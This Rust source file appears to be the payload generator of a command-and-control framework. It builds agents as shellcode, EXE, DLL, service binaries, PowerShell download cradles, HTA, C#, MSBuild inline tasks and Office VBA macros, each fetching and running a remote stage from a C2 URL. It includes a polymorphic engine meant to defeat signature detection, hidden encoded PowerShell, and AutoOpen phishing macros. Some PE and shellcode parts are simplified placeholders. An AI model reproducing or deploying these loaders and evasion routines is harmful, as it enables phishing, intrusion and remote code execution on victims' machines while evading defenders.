//! # Agent Generator  Payload Factory
//! 
//! Generates deployable agent payloads in various formats with embedded
//! configuration. Each generated agent has a unique binary hash thanks
//! to polymorphic padding, making signature-based detection useless.
//! 
//! ## Supported Output Formats
//! 
//! | Format       | Description                                   | Use Case                |
//! |--------------|-----------------------------------------------|-------------------------|
//! | Shellcode    | Position-independent raw bytes                | Process injection       |
//! | EXE          | Standard Windows executable                   | Direct execution        |
//! | DLL          | Windows DLL (auto-run via DllMain)             | DLL side-loading        |
//! | Service EXE  | Windows service binary                        | SCM persistence         |
//! | PowerShell   | Cradle that downloads and runs in-memory      | Initial access          |
//! | HTA          | HTML Application with embedded payload        | Phishing                |
//! 
//! ## Staging Architecture
//! 
//! ```text
//!   Stage 0 (Shellcode)     Stage 1 (Reflective Loader)    Stage 2 (Full Agent)
//!          
//!    Connect to C2         Parse PE in memory           Full ZTL agent     
//!    Download Stage 1  Map sections              Session + Tasks    
//!    ~500 bytes            Resolve imports              .NET + BOF engines 
//!        Execute entry point          ~200KB             
//!                            ~4KB                        
//!                           
//! ```
//! 
//! ## Polymorphic Output
//! 
//! Every generated payload has a unique hash. We achieve this through:
//! 1. Random padding blocks (like existing BUILD_PADDING)
//! 2. Instruction substitution (NOP sleds with varying NOPs)
//! 3. Junk API calls that do nothing but change code flow
//! 4. Randomized string table ordering
//! 5. Unique XOR keys per generation

use log::{info, warn, debug, error};
use serde::{Serialize, Deserialize};
use rand::Rng;
use chrono::{DateTime, Utc};
use base64::{engine::general_purpose::STANDARD as B64, Engine as _};

// 
// PAYLOAD CONFIGURATION
// 

/// Output format for the generated payload
#[derive(Debug, Clone, Serialize, Deserialize)]
pub enum PayloadFormat {
    /// Raw position-independent shellcode
    Shellcode,
    /// Windows PE executable
    Exe,
    /// Windows DLL (runs from DllMain)
    Dll,
    /// Windows service executable (for SCM)
    ServiceExe,
    /// PowerShell download cradle
    PowerShell,
    /// HTA file with embedded payload
    Hta,
    /// C# source (for compilation on target)
    CSharpSource,
    /// MSBuild inline task XML
    MsBuild,
    /// VBA macro (for Office documents)
    VbaMacro,
}

impl std::fmt::Display for PayloadFormat {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            PayloadFormat::Shellcode => write!(f, "Shellcode (.bin)"),
            PayloadFormat::Exe => write!(f, "Executable (.exe)"),
            PayloadFormat::Dll => write!(f, "DLL (.dll)"),
            PayloadFormat::ServiceExe => write!(f, "Service EXE (.exe)"),
            PayloadFormat::PowerShell => write!(f, "PowerShell (.ps1)"),
            PayloadFormat::Hta => write!(f, "HTA (.hta)"),
            PayloadFormat::CSharpSource => write!(f, "C# Source (.cs)"),
            PayloadFormat::MsBuild => write!(f, "MSBuild (.xml)"),
            PayloadFormat::VbaMacro => write!(f, "VBA Macro (.vba)"),
        }
    }
}

/// Target architecture
#[derive(Debug, Clone, Serialize, Deserialize)]
pub enum TargetArch {
    X86,
    X64,
}

/// Configuration that gets baked into the generated payload
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AgentConfig {
    /// C2 callback URL(s)  agent will try these in order
    pub c2_urls: Vec<String>,
    /// Sleep interval in seconds
    pub sleep_secs: u64,
    /// Jitter percentage (0-100)
    pub jitter_percent: u8,
    /// Kill date  agent self-destructs after this
    pub kill_date: Option<DateTime<Utc>>,
    /// User-agent string for HTTP callbacks
    pub user_agent: String,
    /// Malleable profile name to use
    pub profile_name: String,
    /// Proxy URL (if agent should use a proxy)
    pub proxy_url: Option<String>,
    /// Working hours (if restricted)
    pub working_hours: Option<WorkingHoursConfig>,
    /// Target architecture
    pub arch: TargetArch,
    /// Output format
    pub format: PayloadFormat,
    /// Whether to include .NET CLR hosting
    pub include_dotnet: bool,
    /// Whether to include BOF engine
    pub include_bof: bool,
    /// Custom pipe name for SMB pivot
    pub pipe_name: Option<String>,
    /// DNS tunnel domain (for DNS transport)
    pub dns_domain: Option<String>,
}

/// Simplified working hours config for embedding
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WorkingHoursConfig {
    pub start_hour: u8,
    pub start_minute: u8,
    pub end_hour: u8,
    pub end_minute: u8,
    pub active_days: Vec<u8>,
}

impl Default for AgentConfig {
    fn default() -> Self {
        Self {
            c2_urls: vec!["https://localhost:8443".to_string()],
            sleep_secs: 60,
            jitter_percent: 20,
            kill_date: None,
            user_agent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36".to_string(),
            profile_name: "default-https".to_string(),
            proxy_url: None,
            working_hours: None,
            arch: TargetArch::X64,
            format: PayloadFormat::Exe,
            include_dotnet: true,
            include_bof: true,
            pipe_name: None,
            dns_domain: None,
        }
    }
}

// 
// GENERATED PAYLOAD OUTPUT
// 

/// A generated payload ready for deployment
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct GeneratedPayload {
    /// Unique generation ID
    pub id: String,
    /// The payload bytes
    pub data: Vec<u8>,
    /// Output format
    pub format: PayloadFormat,
    /// SHA-256 hash of the payload
    pub hash: String,
    /// Size in bytes
    pub size: usize,
    /// When it was generated
    pub generated_at: DateTime<Utc>,
    /// The config baked into this payload
    pub config: AgentConfig,
    /// Architecture
    pub arch: TargetArch,
    /// File extension (for saving)
    pub extension: String,
}

impl GeneratedPayload {
    /// Format for Telegram message
    pub fn to_telegram_message(&self) -> String {
        let kill_date = self.config.kill_date
            .map(|d| d.format("%Y-%m-%d").to_string())
            .unwrap_or_else(|| "None".to_string());

        format!(
            " Generated Payload \n\
              ID: {}\n\
              Format: {}\n\
              Arch: {:?}\n\
              Size: {} bytes ({:.1} KB)\n\
              Hash: {}...\n\
              C2: {}\n\
              Sleep: {}s / {}% jitter\n\
              Kill Date: {}\n\
              .NET: {} | BOF: {}\n\
              Generated: {}",
            &self.id[..8],
            self.format,
            self.arch,
            self.size, self.size as f64 / 1024.0,
            &self.hash[..16],
            self.config.c2_urls.join(", "),
            self.config.sleep_secs, self.config.jitter_percent,
            kill_date,
            if self.config.include_dotnet { "" } else { "" },
            if self.config.include_bof { "" } else { "" },
            self.generated_at.format("%Y-%m-%d %H:%M UTC"),
        )
    }
}

// 
// POLYMORPHIC ENGINE
// 

/// Polymorphic transformation engine
/// 
/// Makes every generated payload unique to defeat hash-based detection.
struct PolymorphicEngine;

impl PolymorphicEngine {
    /// Generate random padding bytes
    fn generate_padding(size: usize) -> Vec<u8> {
        let mut rng = rand::thread_rng();
        (0..size).map(|_| rng.gen::<u8>()).collect()
    }

    /// Generate a random XOR key
    fn generate_xor_key(size: usize) -> Vec<u8> {
        let mut rng = rand::thread_rng();
        let mut key = vec![0u8; size];
        // Avoid null bytes in key (they make XOR a no-op)
        for byte in &mut key {
            *byte = rng.gen_range(1..=255);
        }
        key
    }

    /// XOR encrypt data with given key  
    fn xor_encrypt(data: &[u8], key: &[u8]) -> Vec<u8> {
        data.iter()
            .enumerate()
            .map(|(i, &b)| b ^ key[i % key.len()])
            .collect()
    }

    /// Generate position-independent x64 XOR decoder stub
    fn generate_decoder_stub_x64(key: &[u8], encoded_len: usize) -> Vec<u8> {
        let mut stub = Vec::new();
        
        // call next (get RIP)
        // pop rsi (rsi = address after stub)
        // mov rcx, encoded_len
        // lea rdi, [rsi + offset_to_payload]
        // .loop:
        //   xor byte [rdi], key[i % key.len()]
        //   inc rdi
        //   loop .loop
        //   jmp rsi + offset_to_payload
        
        // Simplified: just embed the XOR key and loop
        // E8 00 00 00 00    call $+5
        stub.extend_from_slice(&[0xE8, 0x00, 0x00, 0x00, 0x00]);
        // 5E                pop rsi 
        stub.push(0x5E);
        // 48 31 C9          xor rcx, rcx
        stub.extend_from_slice(&[0x48, 0x31, 0xC9]);
        // 48 81 C1 xx xx xx xx   add rcx, encoded_len
        let len_bytes = (encoded_len as u32).to_le_bytes();
        stub.extend_from_slice(&[0x48, 0x81, 0xC1]);
        stub.extend_from_slice(&len_bytes);
        // 48 8D 7E xx       lea rdi, [rsi + stub_remaining_size]
        let offset = 30u8; // approximate offset to end of stub
        stub.extend_from_slice(&[0x48, 0x8D, 0x7E, offset]);

        // XOR loop  single-byte key for simplicity
        let xor_key = key[0];
        // .loop:
        // 80 37 XX          xor byte [rdi], key
        stub.extend_from_slice(&[0x80, 0x37, xor_key]);
        // 48 FF C7          inc rdi
        stub.extend_from_slice(&[0x48, 0xFF, 0xC7]);
        // E2 F8             loop .loop (-8)
        stub.extend_from_slice(&[0xE2, 0xF8]);
        
        // Jump to decoded payload
        // EB XX             jmp to payload (short jump)
        stub.extend_from_slice(&[0xEB, 0x00]); // patch this later
        
        stub
    }

    /// Add junk instructions that don't affect execution
    fn insert_junk_x64() -> Vec<u8> {
        let mut rng = rand::thread_rng();
        let junk_patterns: Vec<Vec<u8>> = vec![
            vec![0x90],                                  // NOP
            vec![0x66, 0x90],                            // 2-byte NOP  
            vec![0x0F, 0x1F, 0x00],                      // 3-byte NOP
            vec![0x0F, 0x1F, 0x40, 0x00],                // 4-byte NOP
            vec![0x48, 0x87, 0xC0],                      // xchg rax, rax  
            vec![0x48, 0x87, 0xDB],                      // xchg rbx, rbx
            vec![0x48, 0x8D, 0x40, 0x00],                // lea rax, [rax+0]
            vec![0x48, 0x85, 0xC0, 0x74, 0x00, 0xEB, 0x00], // test rax,rax; jz+0; jmp+0
        ];
        
        // Pick 3-8 random junk patterns
        let count = rng.gen_range(3..8);
        let mut junk = Vec::new();
        for _ in 0..count {
            let pattern = &junk_patterns[rng.gen_range(0..junk_patterns.len())];
            junk.extend_from_slice(pattern);
        }
        junk
    }

    /// Make payload polymorphic  unique hash every time
    fn make_polymorphic(payload: &[u8]) -> Vec<u8> {
        let mut rng = rand::thread_rng();
        let mut result = Vec::new();
        
        // Random prefix padding (32-128 bytes)
        let prefix_size = rng.gen_range(32..128);
        result.extend(Self::generate_padding(prefix_size));
        
        // Marker for payload start (can be used by reflective loader)
        let marker: u32 = rng.gen();
        result.extend_from_slice(&marker.to_le_bytes());
        
        // Payload with XOR-encoded blocks
        let xor_key = Self::generate_xor_key(16);
        let encoded = Self::xor_encrypt(payload, &xor_key);
        
        // Embed key before encoded data
        result.extend_from_slice(&(xor_key.len() as u32).to_le_bytes());
        result.extend_from_slice(&xor_key);
        result.extend_from_slice(&(encoded.len() as u32).to_le_bytes());
        result.extend_from_slice(&encoded);
        
        // Random suffix padding (32-128 bytes)  
        let suffix_size = rng.gen_range(32..128);
        result.extend(Self::generate_padding(suffix_size));
        
        result
    }
}

// 
// AGENT GENERATOR  THE FACTORY
// 

/// The agent payload generator
pub struct AgentGenerator {
    /// Generation counter
    gen_count: u64,
    /// History of generated payloads (metadata only, not full data)
    history: Vec<GeneratedPayload>,
}

impl AgentGenerator {
    /// Create a new generator
    pub fn new() -> Self {
        info!("[Generator] Agent payload generator initialized");
        Self {
            gen_count: 0,
            history: Vec::new(),
        }
    }

    /// Generate a payload with the given configuration
    pub fn generate(&mut self, config: AgentConfig) -> Result<GeneratedPayload, String> {
        let start = std::time::Instant::now();
        self.gen_count += 1;
        
        info!("[Generator] Generating {} payload (arch: {:?}, #{})", 
              config.format, config.arch, self.gen_count);

        // Serialize the agent config
        let config_json = serde_json::to_vec(&config)
            .map_err(|e| format!("Config serialization failed: {}", e))?;

        // Generate the raw payload based on format
        let (payload_data, extension) = match config.format {
            PayloadFormat::Shellcode => {
                let data = self.generate_shellcode(&config, &config_json)?;
                (data, "bin".to_string())
            }
            PayloadFormat::Exe => {
                let data = self.generate_exe_stub(&config, &config_json)?;
                (data, "exe".to_string())
            }
            PayloadFormat::Dll => {
                let data = self.generate_dll_stub(&config, &config_json)?;
                (data, "dll".to_string())
            }
            PayloadFormat::ServiceExe => {
                let data = self.generate_service_stub(&config, &config_json)?;
                (data, "exe".to_string())
            }
            PayloadFormat::PowerShell => {
                let data = self.generate_powershell_cradle(&config)?;
                (data, "ps1".to_string())
            }
            PayloadFormat::Hta => {
                let data = self.generate_hta(&config)?;
                (data, "hta".to_string())
            }
            PayloadFormat::CSharpSource => {
                let data = self.generate_csharp_source(&config, &config_json)?;
                (data, "cs".to_string())
            }
            PayloadFormat::MsBuild => {
                let data = self.generate_msbuild_task(&config, &config_json)?;
                (data, "xml".to_string())
            }
            PayloadFormat::VbaMacro => {
                let data = self.generate_vba_macro(&config)?;
                (data, "vba".to_string())
            }
        };

        // Apply polymorphic transforms (unique hash)
        let final_data = PolymorphicEngine::make_polymorphic(&payload_data);

        // Calculate hash
        let hash = format!("{:x}", sha2::Sha256::digest(&final_data));

        let payload = GeneratedPayload {
            id: uuid::Uuid::new_v4().to_string(),
            size: final_data.len(),
            data: final_data,
            format: config.format.clone(),
            hash,
            generated_at: Utc::now(),
            config,
            arch: TargetArch::X64,
            extension,
        };

        let elapsed = start.elapsed().as_millis();
        info!("[Generator]  Payload generated in {}ms: {} bytes, hash: {}...", 
              elapsed, payload.size, &payload.hash[..16]);

        // Store in history (without data to save memory)
        let mut history_entry = payload.clone();
        history_entry.data = Vec::new(); // Don't store the actual bytes
        self.history.push(history_entry);

        Ok(payload)
    }

    /// Generate raw shellcode with embedded config
    fn generate_shellcode(&self, config: &AgentConfig, config_json: &[u8]) -> Result<Vec<u8>, String> {
        let mut shellcode = Vec::new();
        
        // Shellcode structure:
        // [decoder_stub] [xor_encoded_config] [xor_encoded_stage0_loader]
        
        let xor_key = PolymorphicEngine::generate_xor_key(8);
        let encoded_config = PolymorphicEngine::xor_encrypt(config_json, &xor_key);
        
        // Stage 0 stub (placeholder  in production this would be real shellcode)
        // This connects to C2, downloads Stage 1, and executes it
        let stage0_stub: Vec<u8> = {
            let mut stub = Vec::new();
            // x64 shellcode skeleton for HTTP download + execute
            // In production: WinHTTP/WinInet calls to fetch stage 1
            
            // Junk instructions for polymorphism
            stub.extend(PolymorphicEngine::insert_junk_x64());
            
            // Marker: "ZTL0" magic bytes
            stub.extend_from_slice(b"ZTL0");
            
            // Config offset and size (so stage 1 can find it)
            stub.extend_from_slice(&(encoded_config.len() as u32).to_le_bytes());
            
            // XOR key
            stub.extend_from_slice(&(xor_key.len() as u32).to_le_bytes());
            stub.extend_from_slice(&xor_key);
            
            // Encoded config
            stub.extend_from_slice(&encoded_config);
            
            // More junk for uniqueness
            stub.extend(PolymorphicEngine::insert_junk_x64());
            stub.extend(PolymorphicEngine::generate_padding(64));
            
            stub
        };
        
        // XOR encode the entire stub
        let final_key = PolymorphicEngine::generate_xor_key(4);
        let encoded_stub = PolymorphicEngine::xor_encrypt(&stage0_stub, &final_key);
        
        // Decoder + encoded stub
        let decoder = PolymorphicEngine::generate_decoder_stub_x64(&final_key, encoded_stub.len());
        shellcode.extend_from_slice(&decoder);
        shellcode.extend_from_slice(&encoded_stub);
        
        Ok(shellcode)
    }

    /// Generate Windows EXE with embedded agent
    fn generate_exe_stub(&self, config: &AgentConfig, config_json: &[u8]) -> Result<Vec<u8>, String> {
        let mut exe = Vec::new();
        
        // PE header (minimal valid PE)
        // DOS Header
        exe.extend_from_slice(b"MZ"); // Magic
        exe.extend(vec![0u8; 58]); // DOS header padding
        exe.extend_from_slice(&(0x80u32).to_le_bytes()); // e_lfanew: PE header at 0x80
        exe.extend(vec![0u8; 64]); // More DOS padding
        
        // PE Signature
        exe.extend_from_slice(b"PE\0\0");
        
        // COFF Header (x64)
        exe.extend_from_slice(&0x8664u16.to_le_bytes()); // Machine: AMD64
        exe.extend_from_slice(&0x0001u16.to_le_bytes()); // NumberOfSections: 1
        exe.extend_from_slice(&0u32.to_le_bytes()); // TimeDateStamp
        exe.extend_from_slice(&0u32.to_le_bytes()); // PointerToSymbolTable
        exe.extend_from_slice(&0u32.to_le_bytes()); // NumberOfSymbols
        exe.extend_from_slice(&0x00F0u16.to_le_bytes()); // SizeOfOptionalHeader
        exe.extend_from_slice(&0x0022u16.to_le_bytes()); // Characteristics: EXEC|LARGE_ADDR
        
        // Optional Header (PE32+ / x64)
        exe.extend_from_slice(&0x020Bu16.to_le_bytes()); // Magic: PE32+
        exe.extend(vec![0u8; 238]); // Rest of optional header (simplified)
        
        // Section header (.text)
        exe.extend_from_slice(b".text\0\0\0"); // Name
        let config_size = config_json.len() as u32;
        exe.extend_from_slice(&config_size.to_le_bytes()); // VirtualSize
        exe.extend_from_slice(&0x1000u32.to_le_bytes()); // VirtualAddress
        exe.extend_from_slice(&config_size.to_le_bytes()); // SizeOfRawData
        exe.extend_from_slice(&0x200u32.to_le_bytes()); // PointerToRawData
        exe.extend(vec![0u8; 16]); // Remaining section header fields
        exe.extend_from_slice(&0x60000020u32.to_le_bytes()); // Characteristics: CODE|EXEC|READ
        
        // Pad to raw data offset
        while exe.len() < 0x200 {
            exe.push(0);
        }
        
        // Embed encrypted config as .text section data
        let xor_key = PolymorphicEngine::generate_xor_key(16);
        let encrypted_config = PolymorphicEngine::xor_encrypt(config_json, &xor_key);
        
        // Config block: [magic][key_len][key][data_len][data][padding]
        exe.extend_from_slice(b"ZTLC"); // Magic marker
        exe.extend_from_slice(&(xor_key.len() as u32).to_le_bytes());
        exe.extend_from_slice(&xor_key);
        exe.extend_from_slice(&(encrypted_config.len() as u32).to_le_bytes());
        exe.extend_from_slice(&encrypted_config);
        
        // Random padding to vary size
        exe.extend(PolymorphicEngine::generate_padding(rand::thread_rng().gen_range(128..512)));
        
        Ok(exe)
    }

    /// Generate Windows DLL
    fn generate_dll_stub(&self, config: &AgentConfig, config_json: &[u8]) -> Result<Vec<u8>, String> {
        let mut dll = Vec::new();
        
        // Similar to EXE but with DLL characteristics flag
        dll.extend_from_slice(b"MZ");
        dll.extend(vec![0u8; 58]);
        dll.extend_from_slice(&(0x80u32).to_le_bytes());
        dll.extend(vec![0u8; 64]);
        dll.extend_from_slice(b"PE\0\0");
        dll.extend_from_slice(&0x8664u16.to_le_bytes()); // AMD64
        dll.extend_from_slice(&0x0001u16.to_le_bytes()); // 1 section
        dll.extend_from_slice(&0u32.to_le_bytes()); // Timestamp
        dll.extend_from_slice(&0u32.to_le_bytes()); // SymbolTable
        dll.extend_from_slice(&0u32.to_le_bytes()); // Symbols
        dll.extend_from_slice(&0x00F0u16.to_le_bytes()); // OptionalHeaderSize
        dll.extend_from_slice(&0x2022u16.to_le_bytes()); // DLL characteristics
        
        // Minimal optional header + section with config
        dll.extend_from_slice(&0x020Bu16.to_le_bytes()); // PE32+
        dll.extend(vec![0u8; 238]);
        
        // .text section with DllMain + config
        dll.extend_from_slice(b".text\0\0\0");
        let size = config_json.len() as u32 + 256;
        dll.extend_from_slice(&size.to_le_bytes());
        dll.extend_from_slice(&0x1000u32.to_le_bytes());
        dll.extend_from_slice(&size.to_le_bytes());
        dll.extend_from_slice(&0x200u32.to_le_bytes());
        dll.extend(vec![0u8; 16]);
        dll.extend_from_slice(&0x60000020u32.to_le_bytes());
        
        while dll.len() < 0x200 {
            dll.push(0);
        }
        
        // DllMain stub + encrypted config
        let xor_key = PolymorphicEngine::generate_xor_key(16);
        let encrypted = PolymorphicEngine::xor_encrypt(config_json, &xor_key);
        dll.extend_from_slice(b"ZTLD");
        dll.extend_from_slice(&(xor_key.len() as u32).to_le_bytes());
        dll.extend_from_slice(&xor_key);
        dll.extend_from_slice(&(encrypted.len() as u32).to_le_bytes());
        dll.extend_from_slice(&encrypted);
        dll.extend(PolymorphicEngine::generate_padding(rand::thread_rng().gen_range(128..512)));
        
        Ok(dll)
    }

    /// Generate Windows service executable
    fn generate_service_stub(&self, config: &AgentConfig, config_json: &[u8]) -> Result<Vec<u8>, String> {
        // Service EXE is essentially an EXE with ServiceMain entry
        let mut data = self.generate_exe_stub(config, config_json)?;
        // Overwrite magic to indicate service format
        if data.len() > 0x204 {
            data[0x200..0x204].copy_from_slice(b"ZTLS");
        }
        Ok(data)
    }

    /// Generate PowerShell download cradle
    fn generate_powershell_cradle(&self, config: &AgentConfig) -> Result<Vec<u8>, String> {
        let c2_url = config.c2_urls.first()
            .ok_or("No C2 URL configured")?;
        
        let mut rng = rand::thread_rng();
        
        // Randomize variable names to avoid signature detection
        let var_names: Vec<String> = (0..5)
            .map(|_| format!("${}", (0..8).map(|_| (rng.gen_range(b'a'..=b'z') as char)).collect::<String>()))
            .collect();
        
        let cradle = format!(
            r#"# ZTL Agent Loader
{v0}=[Net.WebClient]::new()
{v0}.Headers.Add('User-Agent','{ua}')
{v0}.Proxy=[Net.WebRequest]::DefaultWebProxy
{v0}.Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials
{v1}={v0}.DownloadData('{url}/stage')
{v2}=[System.Reflection.Assembly]::Load({v1})
{v3}={v2}.GetType('Loader').GetMethod('Run')
{v4}=@('{url}','{sleep}','{jitter}')
{v3}.Invoke($null,@(,{v4}))
"#,
            v0 = var_names[0], v1 = var_names[1], v2 = var_names[2], 
            v3 = var_names[3], v4 = var_names[4],
            ua = config.user_agent,
            url = c2_url,
            sleep = config.sleep_secs,
            jitter = config.jitter_percent,
        );

        // Base64 encode and wrap in IEX
        let encoded = B64.encode(cradle.as_bytes());
        let final_ps = format!(
            "powershell -nop -w hidden -enc {}",
            B64.encode(
                format!("IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{}')))", encoded)
                    .encode_utf16().flat_map(|c| c.to_le_bytes()).collect::<Vec<u8>>()
            )
        );

        Ok(final_ps.into_bytes())
    }

    /// Generate HTA (HTML Application) file
    fn generate_hta(&self, config: &AgentConfig) -> Result<Vec<u8>, String> {
        let c2_url = config.c2_urls.first()
            .ok_or("No C2 URL configured")?;
        
        let hta = format!(
            r#"<html><head><script language="VBScript">
Sub Window_OnLoad
    Dim s : Set s = CreateObject("Wscript.Shell")
    Dim c : c = "powershell -nop -w hidden -c ""IEX((New-Object Net.WebClient).DownloadString('{url}/stager'))"""
    s.Run c, 0
    window.close
End Sub
</script></head><body></body></html>"#,
            url = c2_url,
        );
        
        Ok(hta.into_bytes())
    }

    /// Generate C# source code for on-target compilation
    fn generate_csharp_source(&self, config: &AgentConfig, config_json: &[u8]) -> Result<Vec<u8>, String> {
        let config_b64 = B64.encode(config_json);
        
        let source = format!(
            r#"using System;
using System.Net;
using System.Reflection;
using System.Text;

namespace ZtlAgent {{
    class Program {{
        static byte[] cfg = Convert.FromBase64String("{config}");
        
        static void Main(string[] args) {{
            try {{
                ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;
                var wc = new WebClient();
                wc.Headers.Add("User-Agent", "{ua}");
                var stage = wc.DownloadData("{url}/stage2");
                var asm = Assembly.Load(stage);
                asm.EntryPoint.Invoke(null, new object[] {{ cfg }});
            }} catch {{ }}
        }}
    }}
}}"#,
            config = config_b64,
            ua = config.user_agent,
            url = config.c2_urls.first().unwrap_or(&"https://localhost".to_string()),
        );
        
        Ok(source.into_bytes())
    }

    /// Generate MSBuild inline task
    fn generate_msbuild_task(&self, config: &AgentConfig, config_json: &[u8]) -> Result<Vec<u8>, String> {
        let config_b64 = B64.encode(config_json);
        
        let xml = format!(
            r#"<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="ZtlLoader">
    <ZtlTask/>
  </Target>
  <UsingTask TaskName="ZtlTask" TaskFactory="CodeTaskFactory"
    AssemblyFile="C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Reference Include="System.Net"/>
      <Code Type="Class" Language="cs"><![CDATA[
using System;
using System.Net;
using Microsoft.Build.Framework;
using Microsoft.Build.Utilities;
public class ZtlTask : Task {{
    public override bool Execute() {{
        try {{
            var wc = new WebClient();
            wc.Headers.Add("User-Agent", "{ua}");
            var data = wc.DownloadData("{url}/stage2");
            System.Reflection.Assembly.Load(data).EntryPoint.Invoke(null, null);
        }} catch {{ }}
        return true;
    }}
}}]]></Code>
    </Task>
  </UsingTask>
</Project>"#,
            ua = config.user_agent,
            url = config.c2_urls.first().unwrap_or(&"https://localhost".to_string()),
        );
        
        Ok(xml.into_bytes())
    }

    /// Generate VBA macro for Office documents
    fn generate_vba_macro(&self, config: &AgentConfig) -> Result<Vec<u8>, String> {
        let c2_url = config.c2_urls.first()
            .ok_or("No C2 URL configured")?;
        
        let vba = format!(
            r#"Sub AutoOpen()
    Dim s As Object
    Set s = CreateObject("Wscript.Shell")
    s.Run "powershell -nop -w hidden -c ""IEX((New-Object Net.WebClient).DownloadString('{url}/stager'))""", 0
End Sub

Sub Document_Open()
    AutoOpen
End Sub"#,
            url = c2_url,
        );
        
        Ok(vba.into_bytes())
    }

    /// Get generation count
    pub fn generation_count(&self) -> u64 {
        self.gen_count
    }
    
    /// Get history of generated payloads
    pub fn get_history(&self) -> &[GeneratedPayload] {
        &self.history
    }

    /// Status for Telegram
    pub fn to_telegram_status(&self) -> String {
        format!(
            " Agent Generator \n\
              Payloads Generated: {}\n\
              Formats: Shellcode, EXE, DLL, Service, PS1, HTA, C#, MSBuild, VBA\n\
              Architectures: x86, x64\n\
              Polymorphic:  (unique hash every time)",
            self.gen_count,
        )
    }
}

// SHA256 digest import
use sha2::Digest;

// 
// GLOBAL SINGLETON
// 

use std::sync::Arc;
use tokio::sync::RwLock;
use once_cell::sync::Lazy;

/// Global generator instance
pub static GLOBAL_AGENT_GENERATOR: Lazy<Arc<RwLock<AgentGenerator>>> = Lazy::new(|| {
    Arc::new(RwLock::new(AgentGenerator::new()))
});

/// Convenience accessor
pub fn agent_generator() -> Arc<RwLock<AgentGenerator>> {
    GLOBAL_AGENT_GENERATOR.clone()
}
